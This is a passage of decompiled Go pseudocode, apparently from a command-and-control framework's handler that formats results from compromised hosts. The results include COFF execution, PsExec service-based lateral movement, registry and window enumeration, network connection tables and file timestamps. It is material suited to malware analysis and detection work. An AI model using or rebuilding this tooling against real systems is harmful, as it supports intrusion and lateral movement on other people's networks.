        LODWORD(a2) = v3427._1;
        if ( v3427._1 == 0 )
          runtime.panicIndex(0, 0, 0);
        if ( *(_QWORD *)(v3427._0 + 8LL) == 2 )
        {
          a6 = *(_QWORD *)v3427._0;
          if ( **(_WORD **)v3427._0 == 12593 )
          {
            v2451 = strings.Join((((1 - ii) >> 63) & 0x10uLL) + v3427._0, v3427._1 - 1LL, ii - 1, unk_90EFF0, 1);
            v2354 = runtime.concatstring2(0, "[*] Coffexec Output:\n\n", 22, v2451._0, v2451._1);
            runtime.deferreturn(v2354._0, v2354._1, v59, v60, v61, v62, v63, v64, v65);
            result._1 = v2354._1;
            result._0 = v2354._0;
            return result;
          }
          if ( *(_WORD *)a6 == 12849 )
          {
            v2450 = strings.Join((((1 - ii) >> 63) & 0x10uLL) + v3427._0, v3427._1 - 1LL, ii - 1, unk_90EFF0, 1);
            v2354 = runtime.concatstring2(0, "[-] Invalid architecture in COFF: ", 34, v2450._0, v2450._1);
            runtime.deferreturn(v2354._0, v2354._1, v52, v53, v54, v55, v56, v57, v58);
            result._1 = v2354._1;
            result._0 = v2354._0;
            return result;
          }
          if ( *(_WORD *)a6 == 13105 )
          {
            v2449 = strings.Join((((1 - ii) >> 63) & 0x10uLL) + v3427._0, v3427._1 - 1LL, ii - 1, unk_90EFF0, 1);
            v2354 = runtime.concatstring2(0, "[-] Cannot find symbol: ", 24, v2449._0, v2449._1);
            runtime.deferreturn(v2354._0, v2354._1, v45, v46, v47, v48, v49, v50, v51);
            result._1 = v2354._1;
            result._0 = v2354._0;
            return result;
          }
        }
      }
      goto LABEL_1046;
    case 13385LL:
      v2354._0 = "ignore";
      v2354._1 = 6;
      runtime.deferreturn((unsigned int)"ignore", a2, 13385, a4, (_DWORD)k, a6, a7, (_DWORD)a8, a9);
      result._1 = v2354._1;
      result._0 = v2354._0;
      return result;
    case 13665LL:
      if ( a7 > 1 )
      {
        *(_QWORD *)&v2357 = &RTYPE_string;
        *((_QWORD *)&v2357 + 1) = &off_910F90;
        *(_QWORD *)&v2358 = &RTYPE_string;
        *((_QWORD *)&v2358 + 1) = &sWindowName;
        v2452 = fmt.Sprintf("%-10s %s<Enter>;<Shift>;<Pause>;", 8, &v2357, 2, 2);
        v2453 = runtime.concatstring3(
                  0,
                  "[*] Active Application Windows:\n\n",
                  33,
                  v2452._0,
                  v2452._1,
                  "\n======================================================\n",
                  56);
        v2286 = (const char *)v2453._0;
        v2034 = v2453._1;
        v3424 = strings.Split(v2396, v2398, unk_90EFF0, 1);
        cap = v3424._0;
        a2 = v3424._1;
        v1908 = v3424._1;
        v2213 = v3424._0;
        ii = 0;
        v17 = v2034;
        k = v2286;
        while ( a2 > ii )
        {
          v2034 = v17;
          v2286 = k;
          v1974 = ii;
          v2086 = 16 * ii;
          if ( (unsigned __int8)strings.Contains(
                                  *(_QWORD *)(16 * ii + cap),
                                  *(_QWORD *)(16 * ii + cap + 8),
                                  "MSCTFIME UI",
                                  11) != 0 )
            v1654 = 0;
          else
            v1654 = strings.Contains(*(_QWORD *)(v2086 + v2213), *(_QWORD *)(v2086 + v2213 + 8), "Default IME", 11) ^ 1;
          if ( v1654 != 0 )
          {
            v3425 = strings.Split(*(_QWORD *)(v2086 + v2213), *(_QWORD *)(v2086 + v2213 + 8), &unk_910A68, 1);
            if ( (__int64)v3425._1 >= 2 )
            {
              if ( *(_QWORD *)(v3425._0 + 8LL) == 1 && **(_BYTE **)v3425._0 == 48 )
              {
                v3203 = strings.Join(v3425._0 + 16LL, v3425._1 - 1LL, v1657 - 1, &unk_910A68, 1);
                v2358 = 0;
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &off_911410;
                v1658 = runtime.convTstring(v3203._0, v3203._1);
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = v1658;
                v3204 = fmt.Sprintf("%-10s %s\n<Cancel>;<Select>;<Delete>;", 9, &v2357, 2, 2);
                v3205 = runtime.concatstring2(0, v2286, v2034, v3204._0, v3204._1);
                v1656 = (const char *)v3205._0;
                v1655 = v3205._1;
              }
              else
              {
                v3206 = strings.Join(
                          (((1 - v1657) >> 63) & 0x10uLL) + v3425._0,
                          v3425._1 - 1LL,
                          v1657 - 1,
                          &unk_910A68,
                          1);
                v2358 = 0;
                *(_QWORD *)&v2357 = &RTYPE_string;
                *((_QWORD *)&v2357 + 1) = &off_911420;
                v1659 = runtime.convTstring(v3206._0, v3206._1);
                *(_QWORD *)&v2358 = &RTYPE_string;
                *((_QWORD *)&v2358 + 1) = v1659;
                v3207 = fmt.Sprintf("%-10s %s\n<Cancel>;<Select>;<Delete>;", 9, &v2357, 2, 2);
                v3208 = runtime.concatstring2(0, v2286, v2034, v3207._0, v3207._1);
                v1656 = (const char *)v3208._0;
                v1655 = v3208._1;
              }
            }
            else
            {
              v1655 = v2034;
              v1656 = v2286;
            }
          }
          else
          {
            v1655 = v2034;
            v1656 = v2286;
          }
          ii = v1974 + 1;
          v17 = v1655;
          k = v1656;
          cap = v2213;
          a2 = v1908;
        }
        goto LABEL_1859;
      }
      goto LABEL_1046;
    case 13932LL:
      if ( a7 > 1 )
      {
        v3417 = strings.Split(a6, a7, unk_90EFF0, 1);
        cap = v3417._0;
        a2 = v3417._1;
        v1901 = v3417._1;
        v2200 = v3417._0;
        ii = 0;
        v17 = 27;
        k = "[*] Registry Enumeration:\n\n";
        while ( a2 > ii )
        {
          v2029 = v17;
          v2281 = k;
          v1968 = ii;
          v2086 = 16 * ii;
          v3418 = strings.Split(*(_QWORD *)(16 * ii + cap), *(_QWORD *)(16 * ii + cap + 8), &unk_910A68, 1);
          if ( v3418._1 == 0 )
            runtime.panicIndex(0, 0, 0);
          if ( *(_QWORD *)(v3418._0 + 8LL) == 2 )
          {
            if ( **(_WORD **)v3418._0 == 16705 )
            {
              v3419 = strings.Split(*(_QWORD *)(v2086 + v2200), *(_QWORD *)(v2086 + v2200 + 8), &unk_84BFBA, 1);
              if ( v3419._1 == 0 )
                runtime.panicIndex(0, 0, 0);
              v2238 = v3419._0;
              v1942 = v1637;
              v1941 = v3419._1;
              v3420 = strings.Split(*(_QWORD *)v3419._0, *(_QWORD *)(v3419._0 + 8LL), &unk_910A68, 1);
              if ( (__int64)v3420._1 >= 2 )
              {
                v3198 = runtime.concatstring4(
                          0,
                          v2281,
                          v2029,
                          "[+] Total Keys: ",
                          16,
                          *(_QWORD *)(v3420._0 + 16LL),
                          *(_QWORD *)(v3420._0 + 24LL),
                          unk_90EFF0,
                          1);
                v1639 = (const char *)v3198._0;
                v1638 = v3198._1;
                v1640 = v2238 + (((1 - v1942) >> 63) & 0x10);
                v2238 = v1640;
                v1641 = --v1941;
                for ( m = 0; m < v1641; m = v1643 + 1 )
                {
                  v1643 = m;
                  v1644 = 16 * m;
                  a7 = *(_QWORD *)(v1644 + v1640 + 8);
                  v1645 = *(_QWORD *)(v1644 + v1640);
                  if ( a7 > 1 )
                  {
                    v2086 = v1643;
                    v3199 = runtime.concatstring4(0, v1639, v1638, "  - ", 4, v1645, a7, unk_90EFF0, 1);
                    v1639 = (const char *)v3199._0;
                    v1638 = v3199._1;
                    v1640 = v2238;
                    v1641 = v1941;
                    v1643 = v2086;
                  }
                }
              }
              else
              {
                v1638 = v2029;
                v1639 = v2281;
              }
              v1630 = v1639;
              v1629 = v1638;
            }
            else if ( **(_WORD **)v3418._0 == 16961 )
            {
              v3421 = strings.Split(*(_QWORD *)(v2086 + v2200), *(_QWORD *)(v2086 + v2200 + 8), &unk_84BFBA, 1);
              if ( v3421._1 == 0 )
                runtime.panicIndex(0, 0, 0);
              v1818 = v1631;
              v2100 = v3421._0;
              v3422 = strings.Split(*(_QWORD *)v3421._0, *(_QWORD *)(v3421._0 + 8LL), &unk_910A68, 1);
              if ( (__int64)v3422._1 >= 2 )
              {
                v3197 = runtime.concatstring4(
                          0,
                          v2281,
                          v2029,
                          "\n[+] Total Values: ",
                          19,
                          *(_QWORD *)(v3422._0 + 16LL),
                          *(_QWORD *)(v3422._0 + 24LL),
                          unk_90EFF0,
                          1);
                v1633 = (uint8 *)v3197._0;
                v1632 = v3197._1;
                v1634 = v2100 + (((1 - v1818) >> 63) & 0x10);
                v2100 = v1634;
                v1635 = v3421._1 - 1LL;
                for ( n = 0; n < v1635; n = v1646 + 1 )
                {
                  v1646 = n;
                  v1647 = 16 * n;
                  v1648 = *(_QWORD *)(v1647 + v1634 + 8);
                  a7 = *(_QWORD *)(v1647 + v1634);
                  if ( v1648 > 1 )
                  {
                    str = v1633;
                    len = v1632;
                    v2086 = v1646;
                    v3423 = strings.Split(a7, v1648, &unk_90F158, 1);
                    if ( (__int64)v3423._1 <= 1 )
                    {
                      v2357 = 0;
                      v2358 = 0;
                      if ( v3423._1 != 0 )
                      {
                        v1652 = runtime.convTstring(*(_QWORD *)v3423._0, *(_QWORD *)(v3423._0 + 8LL));
                        *(_QWORD *)&v2357 = &RTYPE_string;
                        *((_QWORD *)&v2357 + 1) = v1652;
                        runtime.panicIndex(1, v1653, 1);
                      }
                      runtime.panicIndex(0, 0, 0);
                    }
                    v2237 = (_QWORD *)v3423._0;
                    v3200 = strings.Join(v3423._0 + 16LL, v3423._1 - 1LL, v1649 - 1, &unk_90F158, 1);
                    v2348 = (const char *)v3200._0;
                    v2084 = v3200._1;
                    v2357 = 0;
                    v2358 = 0;
                    v1650 = runtime.convTstring(*v2237, v2237[1]);
                    *(_QWORD *)&v2357 = &RTYPE_string;
                    *((_QWORD *)&v2357 + 1) = v1650;
                    v1651 = runtime.convTstring(v2348, v2084);
                    *(_QWORD *)&v2358 = &RTYPE_string;
                    *((_QWORD *)&v2358 + 1) = v1651;
                    v3201 = fmt.Sprintf("  - %-30s: %s\n", 14, &v2357, 2, 2);
                    v3202 = runtime.concatstring2(0, str, len, v3201._0, v3201._1);
                    v1633 = (uint8 *)v3202._0;
                    v1632 = v3202._1;
                    v1634 = v2100;
                    v1646 = v2086;
                    v1635 = v3421._1 - 1LL;
                  }
                }
              }
              else
              {
                v1632 = v2029;
                v1633 = (uint8 *)v2281;
              }
              v1630 = (const char *)v1633;
              v1629 = v1632;
            }
            else
            {
              v1629 = v2029;
              v1630 = v2281;
            }
          }
          else
          {
            v1629 = v2029;
            v1630 = v2281;
          }
          LODWORD(a6) = v1968 + 1;
          a2 = v1901;
          v17 = v1629;
          k = v1630;
          cap = v2200;
          ii = v1968 + 1;
        }
        goto LABEL_1859;
      }
      goto LABEL_1046;
    case 14334LL:
      if ( a7 <= 1 )
        goto LABEL_1046;
      v3410 = strings.Split(a6, a7, unk_90EFF0, 1);
      if ( v3410._1 != 0 )
      {
        v2196 = (_QWORD *)v3410._0;
        v1899 = v3410._1;
        v3411 = strings.Split(*(_QWORD *)v3410._0, *(_QWORD *)(v3410._0 + 8LL), &unk_910A68, 1);
        if ( v3411._1 == 0 )
          runtime.panicIndex(0, 0, 0);
        if ( *(_QWORD *)(v3411._0 + 8LL) == 2 )
        {
          if ( **(_WORD **)v3411._0 == 12593 )
          {
            v2357 = 0;
            v2358 = 0;
            if ( v3411._1 <= 1u )
              runtime.panicIndex(1, v3411._1, 1);
            v2102 = v3411._0;
            v1819 = v3411._1;
            v108 = runtime.convTstring(*(_QWORD *)(v3411._0 + 16LL), *(_QWORD *)(v3411._0 + 24LL));
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = v108;
            if ( v1819 <= 2 )
              runtime.panicIndex(2, v109, 2);
            v110 = runtime.convTstring(*(_QWORD *)(v2102 + 32), *(_QWORD *)(v2102 + 40));
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v110;
            v2456 = fmt.Sprintf("[+] File uploaded to host '%s' => %s\n", 37, &v2357, 2, 2);
            v2457 = runtime.concatstring2(0, "[*] PsExec Output:\n", 19, v2456._0, v2456._1);
            v1744 = (const char *)v2457._0;
            a2 = v2457._1;
          }
          else
          {
            a2 = 19;
            v1744 = "[*] PsExec Output:\n";
          }
        }
        else
        {
          a2 = 19;
          v1744 = "[*] PsExec Output:\n";
        }
        if ( v1899 >= 2 )
        {
          v2027 = a2;
          v2279 = v1744;
          v3412 = strings.Split(v2196[2], v2196[3], &unk_910A68, 1);
          if ( v3412._1 == 0 )
            runtime.panicIndex(0, 0, 0);
          if ( *(_QWORD *)(v3412._0 + 8LL) == 2 )
          {
            if ( **(_WORD **)v3412._0 == 13105 )
            {
              v2355 = 0;
              if ( v3412._1 <= 1u )
                runtime.panicIndex(1, v3412._1, 1);
              v111 = runtime.convTstring(*(_QWORD *)(v3412._0 + 16LL), *(_QWORD *)(v3412._0 + 24LL));
              *(_QWORD *)&v2355 = &RTYPE_string;
              *((_QWORD *)&v2355 + 1) = v111;
              v2458 = fmt.Sprintf("  - Service '%s' created\n", 25, &v2355, 1, 1);
              v2459 = runtime.concatstring2(0, v2279, v2027, v2458._0, v2458._1);
              v1744 = (const char *)v2459._0;
              a2 = v2459._1;
            }
            else
            {
              a2 = v2027;
              v1744 = v2279;
            }
          }
          else
          {
            a2 = v2027;
            v1744 = v2279;
          }
          if ( v1899 >= 3 )
          {
            v2086 = a2;
            str = (uint8 *)v1744;
            v3413 = strings.Split(v2196[4], v2196[5], &unk_910A68, 1);
            if ( v3413._1 == 0 )
              runtime.panicIndex(0, 0, 0);
            if ( *(_QWORD *)(v3413._0 + 8LL) == 2 )
            {
              if ( **(_WORD **)v3413._0 == 12593 )
              {
                v2460 = runtime.concatstring2(0, str, v2086, "  - Service started successfully", 32);
                v1744 = (const char *)v2460._0;
                a2 = v2460._1;
              }
              else
              {
                a2 = v2086;
                v1744 = (const char *)str;
              }
            }
            else
            {
              a2 = v2086;
              v1744 = (const char *)str;
            }
          }
        }
      }
      else
      {
        a2 = 19;
        v1744 = "[*] PsExec Output:\n";
      }
LABEL_1277:
      v2354._0 = v1744;
      v2354._1 = a2;
      runtime.deferreturn((_DWORD)v1744, a2, ii, a4, (_DWORD)k, a6, a7, (_DWORD)a8, a9);
      result._1 = v2354._1;
      result._0 = v2354._0;
      return result;
    case 14609LL:
      if ( a7 != 0 )
      {
        main.addToBadgerMeta(a4, (__int64)k, (__int64)&unk_84C174, 3, a6, a7);
        v2354 = runtime.concatstring2(0, "[*] Directory changed to: ", 26, v2396, v2398);
        runtime.deferreturn(v2354._0, v2354._1, v101, v102, v103, v104, v105, v106, v107);
        result._1 = v2354._1;
        result._0 = v2354._0;
        return result;
      }
      goto LABEL_900;
    case 14771LL:
      if ( a7 <= 1 )
        goto LABEL_1046;
      v3414 = strings.Split(a6, a7, unk_90EFF0, 1);
      v1912 = v3414._1;
      v2218 = v3414._0;
      v2373[0] = &RTYPE_string;
      v2373[1] = &off_911270;
      v2373[2] = &RTYPE_string;
      v2373[3] = &sLocalAddress;
      v2373[4] = &RTYPE_string;
      v2373[5] = &sForeignAddress;
      v2373[6] = &RTYPE_string;
      v2373[7] = &off_9112A0;
      v2373[8] = &RTYPE_string;
      v2373[9] = &off_9112B0;
      v2373[10] = &RTYPE_string;
      v2373[11] = &off_9112C0;
      v2454 = fmt.Sprintf("[*] Network Statistics:\n\n%-10s %-25s %-25s %-20s %-10s %s", 57, v2373, 6, 6);
      v2455 = runtime.concatstring2(
                0,
                v2454._0,
                v2454._1,
                "\n"
                "===========================================================================================================\n",
                109);
      v1744 = (const char *)v2455._0;
      a2 = v2455._1;
      ii = 0;
LABEL_2126:
      if ( v1912 <= ii )
        goto LABEL_1277;
      v2038 = a2;
      v2290 = v1744;
      v1977 = ii;
      v3415 = strings.Split(*(_QWORD *)(16 * ii + v2218), *(_QWORD *)(16 * ii + v2218 + 8), &unk_90EFE0, 1);
      v1803 = v3415._0;
      v1804 = v3415._1;
      v2062 = v3415._1;
      v2314 = v3415._0;
      v1605 = 0;
      v1606 = 0;
      v1607 = 0;
      v1608 = nullptr;
      v1609 = 0;
      v1610 = nullptr;
      v1611 = 0;
      v1612 = nullptr;
      v1613 = 0;
      v1614 = 0;
      v2229 = 0;
      v2226 = nullptr;
      v1615 = 0;
      while ( 1 )
      {
        v1934 = v1605;
        v2227 = v1606;
        v1935 = v1607;
        v2228 = v1608;
        v1932 = v1609;
        v2225 = v1610;
        v1937 = v1611;
        v2230 = v1612;
        v1936 = v1613;
        if ( v1804 <= v1615 )
        {
          memset(v2373, 0, sizeof(v2373));
          v1599 = runtime.convTstring(v2226, v1614);
          v2373[0] = &RTYPE_string;
          v2373[1] = v1599;
          v1600 = runtime.convTstring(v2229, v1936);
          v2373[2] = &RTYPE_string;
          v2373[3] = v1600;
          v1601 = runtime.convTstring(v2230, v1937);
          v2373[4] = &RTYPE_string;
          v2373[5] = v1601;
          v1602 = runtime.convTstring(v2225, v1932);
          v2373[6] = &RTYPE_string;
          v2373[7] = v1602;
          v1603 = runtime.convTstring(v2228, v1935);
          v2373[8] = &RTYPE_string;
          v2373[9] = v1603;
          v1604 = runtime.convTstring(v2227, v1934);
          v2373[10] = &RTYPE_string;
          v2373[11] = v1604;
          v3194 = fmt.Sprintf("%-10s %-25s %-25s %-20s %-10s %s\n", 33, v2373, 6, 6);
          v3195 = runtime.concatstring2(0, v2290, v2038, v3194._0, v3194._1);
          v1744 = (const char *)v3195._0;
          a2 = v3195._1;
          ii = v1977 + 1;
          goto LABEL_2126;
        }
        v1933 = v1614;
        v1986 = v1615;
        v3416 = strings.Split(*(_QWORD *)(16 * v1615 + v1803), *(_QWORD *)(16 * v1615 + v1803 + 8), &unk_910A68, 1);
        if ( (__int64)v3416._1 >= 2 )
          break;
        v1613 = v1936;
        v1611 = v1937;
        v1619 = v1932;
        v1618 = v1935;
        v1622 = v1933;
        v1620 = v1934;
        v1624 = v2229;
        v1612 = v2230;
        v1621 = v2225;
        v1608 = v2228;
        v1623 = v2226;
        v1606 = v2227;
LABEL_2129:
        v2229 = v1624;
        v2226 = v1623;
        v1609 = v1619;
        v1610 = v1621;
        v1615 = v1986 + 1;
        v1605 = v1620;
        v1614 = v1622;
        v1804 = v2062;
        v1607 = v1618;
        v1803 = v2314;
      }
      if ( *(_QWORD *)(v3416._0 + 8LL) == 1 )
      {
        v1617 = *(_BYTE **)v3416._0;
        if ( **(_BYTE **)v3416._0 == 84 )
        {
          v1613 = *(_QWORD *)(v3416._0 + 24LL);
          v1618 = v1935;
          v1619 = v1932;
          v1620 = v1934;
          v1611 = v1937;
          v1608 = v2228;
          v1621 = v2225;
          v1606 = v2227;
          v1612 = v2230;
          v1622 = 3;
          v1623 = &unk_84C17A;
          v1624 = *(_QWORD *)(v3416._0 + 16LL);
          goto LABEL_2129;
        }
        switch ( *v1617 )
        {
          case 'U':
            v1613 = *(_QWORD *)(v3416._0 + 24LL);
            v1620 = v1934;
            v1619 = v1932;
            v1618 = v1935;
            v1606 = v2227;
            v1621 = v2225;
            v1608 = v2228;
            v1622 = 3;
            v1623 = &unk_84C17D;
            v1624 = *(_QWORD *)(v3416._0 + 16LL);
            v1612 = (char *)&unk_84C180;
            v1611 = 3;
            goto LABEL_2129;
          case '0':
            v1619 = 9;
            v1611 = 9;
            v1620 = v1934;
            v1618 = v1935;
            v1621 = "LISTENING";
            v1612 = "0.0.0.0:0";
            v1606 = v2227;
            v1608 = v2228;
LABEL_2178:
            v1622 = v1933;
            v1623 = v2226;
            v1613 = v1936;
            v1624 = v2229;
            goto LABEL_2129;
          case '1':
            if ( (__int64)v3416._1 < 3 )
            {
              v1619 = v1932;
              v1621 = v2225;
              goto LABEL_2170;
            }
            v1625 = *(_QWORD *)(v3416._0 + 40LL);
            v1626 = *(_BYTE **)(v3416._0 + 32LL);
            if ( v1625 == 1 )
            {
              switch ( *v1626 )
              {
                case '1':
                  v1619 = 6;
                  v1621 = "CLOSED";
LABEL_2170:
                  v1611 = *(_QWORD *)(v3416._0 + 24LL);
                  v1612 = *(char **)(v3416._0 + 16LL);
                  v1618 = v1935;
                  v1620 = v1934;
                  v1608 = v2228;
                  v1606 = v2227;
                  goto LABEL_2178;
                case '2':
                  v1619 = 9;
                  v1621 = "LISTENING";
                  goto LABEL_2170;
                case '3':
                  v1619 = 8;
                  v1621 = "SYN_SENT";
                  goto LABEL_2170;
                case '4':
                  v1619 = 8;
                  v1621 = "SYN_RCVD";
                  goto LABEL_2170;
                case '5':
                  v1619 = 11;
                  v1621 = "ESTABLISHED";
                  goto LABEL_2170;
                case '6':
                  v1619 = 9;
                  v1621 = "FIN_WAIT1";
                  goto LABEL_2170;
                case '7':
                  v1619 = 9;
                  v1621 = "FIN_WAIT2";
                  goto LABEL_2170;
                case '8':
                  v1619 = 10;
                  v1621 = "CLOSE_WAIT";
                  goto LABEL_2170;
                case '9':
                  v1619 = 7;
                  v1621 = "CLOSING<CTRL>;<Help>;<Menu>;<Play>;<Zoom>;";
                  goto LABEL_2170;
                default:
                  break;
              }
            }
            if ( v1625 == 2 )
            {
              switch ( *(_WORD *)v1626 )
              {
                case 0x3031:
                  v1619 = 8;
                  v1621 = "LAST_ACK";
                  break;
                case 0x3131:
                  v1619 = 9;
                  v1621 = "TIME_WAIT";
                  break;
                case 0x3231:
                  v1619 = 10;
                  v1621 = "DELETE_TCB";
                  break;
                default:
                  v1619 = v1932;
                  v1621 = v2225;
                  break;
              }
            }
            else
            {
              v1619 = v1932;
              v1621 = v2225;
            }
            goto LABEL_2170;
          case '2':
            v1627 = *(_QWORD *)(v3416._0 + 24LL);
            v1608 = *(uint8 **)(v3416._0 + 16LL);
            if ( (__int64)v3416._1 >= 3 )
            {
              v2086 = *(_QWORD *)(v3416._0 + 24LL);
              str = v1608;
              v3196 = strings.Join(v3416._0 + 32LL, v3416._1 - 2LL, v1616 - 2, &unk_910A68, 1);
              v1628 = v3196._0;
              v1620 = v3196._1;
              v1627 = v2086;
              v1608 = str;
            }
            else
            {
              v1620 = v1934;
              v1628 = v2227;
            }
            break;
          default:
            v1620 = v1934;
            v1628 = v2227;
            v1627 = v1935;
            v1608 = v2228;
            break;
        }
      }
      else
      {
        v1620 = v1934;
        v1628 = v2227;
        v1627 = v1935;
        v1608 = v2228;
      }
      v1619 = v1932;
      v1606 = v1628;
      v1611 = v1937;
      v1612 = v2230;
      v1618 = v1627;
      v1621 = v2225;
      goto LABEL_2178;
    case 15033LL:
      if ( a7 > 1 )
      {
        v3405 = strings.Split(a6, a7, &unk_910A68, 1);
        LODWORD(a2) = v3405._1;
        if ( (__int64)v3405._1 >= 2 && *(_QWORD *)(v3405._0 + 8LL) == 2 )
        {
          a6 = *(_QWORD *)v3405._0;
          if ( **(_WORD **)v3405._0 == 12849 )
          {
            v2354 = runtime.concatstring2(
                      0,
                      "[-] Unreachable: ",
                      17,
                      *(_QWORD *)(v3405._0 + 16LL),
                      *(_QWORD *)(v3405._0 + 24LL));
            runtime.deferreturn(v2354._0, v2354._1, v156, v157, v158, v159, v160, v161, v162);
            result._1 = v2354._1;
            result._0 = v2354._0;
            return result;
          }
          if ( *(_WORD *)a6 == 13105 )
          {
            v2354 = runtime.concatstring2(
                      0,
                      "[-] Cannot resolve: ",
                      20,
                      *(_QWORD *)(v3405._0 + 16LL),
                      *(_QWORD *)(v3405._0 + 24LL));
            runtime.deferreturn(v2354._0, v2354._1, v149, v150, v151, v152, v153, v154, v155);
            result._1 = v2354._1;
            result._0 = v2354._0;
            return result;
          }
          v2174 = (_QWORD *)v3405._0;
          if ( *(_WORD *)a6 == 16705 )
          {
            if ( (__int64)v3405._1 >= 4 )
            {
              v2357 = 0;
              v2358 = 0;
              v129 = runtime.convTstring(*(_QWORD *)(v3405._0 + 16LL), *(_QWORD *)(v3405._0 + 24LL));
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = v129;
              v130 = runtime.convTstring(v2174[4], v2174[5]);
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v130;
              v2464 = fmt.Sprintf("[*] %s => %s\n", 13, &v2357, 2, 2);
              v2263 = v2464._0;
              v2011 = v2464._1;
              v2357 = 0;
              v2358 = 0;
              v131 = runtime.convTstring(v2174[4], v2174[5]);
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = v131;
              v132 = runtime.convTstring(v2174[6], v2174[7]);
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v132;
              v2465 = fmt.Sprintf("[+] TTL to %s => %s", 19, &v2357, 2, 2);
              v2354 = runtime.concatstring2(0, v2263, v2011, v2465._0, v2465._1);
              runtime.deferreturn(v2354._0, v2354._1, v133, v134, v135, v136, v137, v138, v139);
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            }
          }
          else if ( *(_WORD *)a6 == 16961 && (__int64)v3405._1 >= 4 )
          {
            v2357 = 0;
            v2358 = 0;
            v140 = runtime.convTstring(*(_QWORD *)(v3405._0 + 16LL), *(_QWORD *)(v3405._0 + 24LL));
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = v140;
            v141 = runtime.convTstring(v2174[6], v2174[7]);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v141;
            v2354 = fmt.Sprintf("[*] TTL to %s => %s", 19, &v2357, 2, 2);
            runtime.deferreturn(v2354._0, v2354._1, v142, v143, v144, v145, v146, v147, v148);
            result._1 = v2354._1;
            result._0 = v2354._0;
            return result;
          }
        }
      }
      goto LABEL_1046;
    case 15077LL:
      if ( a7 <= 1 )
        goto LABEL_1046;
      v3407 = strings.Split(a6, a7, unk_90EFF0, 1);
      if ( v3407._1 == 0 )
        runtime.panicIndex(0, 0, 0);
      v1919 = v112;
      v2176 = v3407._0;
      v1883 = v3407._1;
      v2461 = runtime.concatstring3(
                0,
                "[*] File: ",
                10,
                *(_QWORD *)v3407._0,
                *(_QWORD *)(v3407._0 + 8LL),
                &unk_84C01D,
                2);
      v2358 = 0;
      *(_QWORD *)&v2357 = &RTYPE_string;
      *((_QWORD *)&v2357 + 1) = &off_911AE0;
      if ( v1883 <= 1 )
        runtime.panicIndex(1, v2461._1, 1);
      v2013 = v2461._1;
      v2265 = (const char *)v2461._0;
      v113 = runtime.convTstring(*(_QWORD *)(v2176 + 16), *(_QWORD *)(v2176 + 24));
      *(_QWORD *)&v2358 = &RTYPE_string;
      *((_QWORD *)&v2358 + 1) = v113;
      v2462 = fmt.Sprintf("  - %-18s: %s\n", 14, &v2357, 2, 2);
      v2463 = runtime.concatstring2(0, v2265, v2013, v2462._0, v2462._1);
      v1744 = (const char *)v2463._0;
      a2 = v2463._1;
      ii = v1883 - 2;
      LODWORD(k) = v2176;
      v114 = v2176 + (((2 - v1919) >> 63) & 0x20);
      if ( (__int64)(v1883 - 2) < 4 )
        goto LABEL_1046;
      v1883 -= 2LL;
      v2176 += ((2 - v1919) >> 63) & 0x20;
      k = nullptr;
      while ( 1 )
      {
        if ( (__int64)k >= ii )
          goto LABEL_1277;
        v2013 = a2;
        v2265 = v1744;
        v1956 = k;
        v2086 = 16LL * (_QWORD)k;
        v3408 = strings.Split(
                  *(_QWORD *)(16LL * (_QWORD)k + v114),
                  *(_QWORD *)(16LL * (_QWORD)k + v114 + 8),
                  &unk_910A68,
                  1);
        if ( v3408._1 == 0 )
          runtime.panicIndex(0, 0, 0);
        if ( *(_QWORD *)(v3408._0 + 8LL) == 2 )
        {
          v1588 = *(_WORD **)v3408._0;
          if ( **(_WORD **)v3408._0 == 16705 )
          {
            v3179 = strings.Join((((1 - v1587) >> 63) & 0x10uLL) + v3408._0, v3408._1 - 1LL, v1587 - 1, &unk_910A68, 1);
            v2358 = 0;
            *(_QWORD *)&v2357 = &RTYPE_string;
            *((_QWORD *)&v2357 + 1) = &sCreationTime;
            v1592 = runtime.convTstring(v3179._0, v3179._1);
            *(_QWORD *)&v2358 = &RTYPE_string;
            *((_QWORD *)&v2358 + 1) = v1592;
            v3180 = fmt.Sprintf("  - %-18s: %s\n", 14, &v2357, 2, 2);
            v3181 = runtime.concatstring2(0, v2265, v2013, v3180._0, v3180._1);
            v1744 = (const char *)v3181._0;
            a2 = v3181._1;
            goto LABEL_2098;
          }
          switch ( *v1588 )
          {
            case 0x4241:
              v3176 = strings.Join(
                        (((1 - v1587) >> 63) & 0x10uLL) + v3408._0,
                        v3408._1 - 1LL,
                        v1587 - 1,
                        &unk_910A68,
                        1);
              v2358 = 0;
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = &sLastAccessTime;
              v1591 = runtime.convTstring(v3176._0, v3176._1);
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v1591;
              v3177 = fmt.Sprintf("  - %-18s: %s\n", 14, &v2357, 2, 2);
              v3178 = runtime.concatstring2(0, v2265, v2013, v3177._0, v3177._1);
              v1744 = (const char *)v3178._0;
              a2 = v3178._1;
              goto LABEL_2098;
            case 0x4341:
              v3173 = strings.Join(
                        (((1 - v1587) >> 63) & 0x10uLL) + v3408._0,
                        v3408._1 - 1LL,
                        v1587 - 1,
                        &unk_910A68,
                        1);
              v2358 = 0;
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = &sLastWriteTime;
              v1590 = runtime.convTstring(v3173._0, v3173._1);
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v1590;
              v3174 = fmt.Sprintf("  - %-18s: %s\n", 14, &v2357, 2, 2);
              v3175 = runtime.concatstring2(0, v2265, v2013, v3174._0, v3174._1);
              v1744 = (const char *)v3175._0;
              a2 = v3175._1;
              goto LABEL_2098;
            case 0x4441:
              v3170 = strings.Join(
